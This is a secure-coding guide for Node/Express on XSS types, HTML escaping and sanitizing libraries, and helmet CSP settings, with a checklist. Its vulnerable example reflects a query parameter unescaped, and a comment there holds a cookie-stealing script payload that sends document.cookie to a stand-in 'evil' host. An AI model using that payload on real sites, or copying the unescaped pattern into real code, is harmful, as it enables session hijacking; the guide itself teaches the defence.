# 05 — XSS (Cross-Site Scripting) and CSP

XSS runs an attacker's JavaScript in another user's browser, where it can steal sessions, act as that user, or change the page.

## Types
- **Stored**: a script saved in the DB (comment, profile name) runs for every viewer
- **Reflected**: a script in the URL is echoed back in the response
- **DOM-based**: frontend JS writes untrusted data into `innerHTML`

## Packages
| Package | Use |
|---|---|
| `helmet` | Sets a Content-Security-Policy header (and others) |
| `dompurify` + `jsdom` / `isomorphic-dompurify` | Sanitize HTML when you **must** allow rich text |
| `sanitize-html` | Allowlist-based HTML sanitizer |
| `escape-html` | Escape strings for HTML |

## ❌ Vulnerable
```js
app.get('/search', (req, res) => {
  res.send(`<h1>Results for ${req.query.q}</h1>`); // q=<script>fetch('//evil?c='+document.cookie)</script>
});
```

## ✅ Secure
```js
const escapeHtml = require('escape-html');
res.send(`<h1>Results for ${escapeHtml(req.query.q)}</h1>`);

// Rich text (blog posts, comments with formatting)
const DOMPurify = require('isomorphic-dompurify');
const clean = DOMPurify.sanitize(userHtml, { ALLOWED_TAGS: ['b', 'i', 'a', 'p'] });
```

Template engines (EJS `<%= %>`, Handlebars `{{ }}`, React JSX) escape by default.
The danger is the escape hatches: `<%- %>`, `{{{ }}}`, `dangerouslySetInnerHTML`, `innerHTML`.

## CSP: the second layer
Even if XSS slips through, CSP stops inline or foreign scripts from running.
```js
const helmet = require('helmet');
app.use(helmet.contentSecurityPolicy({
  directives: {
    defaultSrc: ["'self'"],
    scriptSrc: ["'self'"],          // no inline scripts, no eval
    objectSrc: ["'none'"],
    frameAncestors: ["'none'"],     // also stops clickjacking
  },
}));
```

## Checklist
- [ ] Escape output for its context (HTML, attribute, JS, URL)
- [ ] Sanitize with an allowlist if rich HTML is needed
- [ ] CSP without `'unsafe-inline'` / `'unsafe-eval'`
- [ ] Session cookies are `HttpOnly` (JS can't read them)
- [ ] JSON APIs send `Content-Type: application/json`
